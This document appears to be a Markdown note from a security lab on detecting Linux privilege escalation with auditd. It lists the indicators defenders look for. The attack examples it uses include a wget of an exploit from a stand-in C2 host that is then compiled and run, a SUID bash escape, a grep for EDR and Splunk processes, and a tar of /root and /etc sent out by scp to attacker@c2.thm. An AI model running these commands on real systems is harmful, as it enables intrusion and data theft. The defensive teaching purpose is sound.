# Privilege Escalation Detection

## Common Escalation Vectors

### 1. Kernel Exploit

```bash
# Discovery: Identify old kernel
uname -r  # Returns 4.4 (vulnerable)

# Exploitation
wget http://c2-server.thm/pwnkit.c -O /tmp/pwnkit.c
gcc /tmp/pwnkit.c -o /tmp/pwnkit
chmod +x /tmp/pwnkit
/tmp/pwnkit  # Exploit runs
```

### 2. SUID Binary

```bash
# Discovery
find /bin -perm 4000  # Find SUID binaries

# Exploitation
/bin/env /bin/bash -p  # SUID env vulnerability
```

### 3. SSH Key

```bash
# Discovery
ls /etc/ssh  # Find ssh-backup-key

# Exploitation
ssh root@127.0.0.1 -i ssh-backup-key
```

## Detection via UID Change

### Before & After Comparison

```bash
# Detect privilege escalation by comparing UID before and after exploit

ausearch -i -x pwnkit
# BEFORE: ppid=24302 pid=24304 uid=serviceuser

ausearch -i --ppid 24304  # Child process
# AFTER: ppid=24304 pid=24310 uid=root

# UID Changed: serviceuser → root = PRIVILEGE ESCALATION DETECTED
```

### Complete Attack Pattern

```bash
# 1. DISCOVERY SPIKE
whoami              # Returns www-data
id; pwd; ls -la
ps aux | egrep "edr|splunk|elastic"
uname -r            # Identifies old kernel

# 2. TOOL DOWNLOAD
wget http://c2.thm/pwnkit.c -O /tmp/pwnkit.c
gcc /tmp/pwnkit.c -o /tmp/pwnkit
chmod +x /tmp/pwnkit
/tmp/pwnkit         # Execution attempt

# 3. PRIVILEGE CONFIRMATION
whoami              # Now returns root

# 4. DATA EXFILTRATION
tar czf dump.tar.gz /root /etc/
scp dump.tar.gz attacker@c2.thm:~
```

## Detection Indicators

✅ Spike of discovery commands (unusual for service account)  
✅ Download to /tmp or /var/tmp  
✅ UID/GID change in auditd logs  
✅ UID before = service account, UID after = root  
✅ Security tools discovery (edr, splunk, elastic)  
✅ Old kernel version detected  
✅ Exploit binary execution  

